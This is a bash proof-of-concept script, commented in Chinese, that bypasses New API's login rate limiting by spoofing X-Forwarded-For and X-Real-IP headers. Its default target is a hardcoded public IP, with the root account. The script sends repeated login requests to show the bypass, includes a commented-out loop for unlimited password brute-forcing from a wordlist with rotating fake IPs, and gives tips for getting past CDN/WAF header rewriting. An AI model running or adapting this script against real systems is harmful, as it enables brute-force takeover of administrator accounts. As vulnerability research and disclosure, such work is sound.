#!/usr/bin/env bash
# New API CriticalRateLimit 限速键 = gin c.ClientIP()，且服务端信任客户端提交的
# X-Forwarded-For / X-Real-IP → 每请求轮换伪造头即可无限重置限速桶。
# 实测目标：43.161.253.243:3000（New API v1.0.0-rc.10，响应头 X-New-Api-Version）
# 用法：T=host:port U=root bash poc.sh
# 必须 --noproxy '*'（本地代理会污染结论）；以 HTTP 状态码为判据。
# 影响面：/api/user/login 及其它 CriticalRateLimit 保护端点（注册/找回等）→ 可无上限口令爆破。

T=${T:-43.161.253.243:3000}
U=${U:-root}                 # 目标用户名（实测目标存在 root/admin 等管理账号）
P='Probe!x9k2'               # 探针口令（仅用于触发限速，非字典）

body() { printf '{"username":"%s","password":"%s"}' "$U" "$P"; }

echo '[1] 基线饱和：不带伪造头连发，直到出现 429'
for i in $(seq 1 25); do
  printf '%s ' "$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
    -X POST "http://$T/api/user/login" -H 'Content-Type: application/json' \
    --data "$(body)")"
done; echo
# 实测（rc.10）：200×20，第 21 次起 429（HTTP/1.1 429 Too Many Requests，Content-Length: 0）

echo '[2] A/B 分叉：同一时刻，无头=429，带随机 XFF=200'
a=$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' -X POST "http://$T/api/user/login" \
     -H 'Content-Type: application/json' --data "$(body)")
b=$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' -X POST "http://$T/api/user/login" \
     -H 'Content-Type: application/json' -H "X-Forwarded-For: 198.51.100.$(( (RANDOM % 250) + 2 ))" \
     --data "$(body)")
echo "no-header=$a  random-XFF=$b"
# 实测 6/6 轮均为 429 vs 200 → 限速键取客户端可控转发头，绕过成立

echo '[3] 固定同一 XFF 测阈值（证明限速键=该 XFF 值，各 XFF 独立计数）'
for i in $(seq 1 25); do
  printf '%s ' "$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
    -X POST "http://$T/api/user/login" -H 'Content-Type: application/json' \
    -H 'X-Forwarded-For: 198.51.100.77' --data "$(body)")"
done; echo
# 实测：固定 XFF 198.51.100.77 连发 25 次 → 200×20 后 429；随即换 198.51.100.78 → 立即 200

echo '[4] X-Real-IP 单独伪造'
for ip in 198.51.100.11 198.51.100.12 198.51.100.13; do
  printf 'X-Real-IP %s -> %s\n' "$ip" "$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
    -X POST "http://$T/api/user/login" -H 'Content-Type: application/json' \
    -H "X-Real-IP: $ip" --data "$(body)")"
done
# 实测 3/3 → 200

# [5] 无限爆破形态（每请求轮换假 IP）：仅示意，务必确认授权与合规边界
# while read -r pw; do
#   curl -s --noproxy '*' -X POST "http://$T/api/user/login" \
#     -H 'Content-Type: application/json' \
#     -H "X-Forwarded-For: 198.51.100.$(( (RANDOM % 250) + 2 ))" \
#     --data "{\"username\":\"$U\",\"password\":\"$pw\"}"
# done < wordlist.txt
# 成功判据：HTTP 200 {"data":{"id":<uid>,"role":...},"success":true} + Set-Cookie: session=...

# 失败时的常见原因：
# * 带随机 XFF 仍 429：限速键取 RemoteAddr 且 trustproxy 配置正确（伪造头不被采信）→ 本条不适用
# * 前置 CDN/WAF 覆写 XFF（如 Cloudflare 会覆写 CF-Connecting-IP）：需直连源站，否则伪造头到不了应用
# * 出现 444/连接重置：是 IP 黑名单或 WAF 层，换出口 IP 而非换头
# * 其它 CriticalRateLimit 端点（/api/user/register、找回等）阈值可能不同，注意 429 的 Retry-After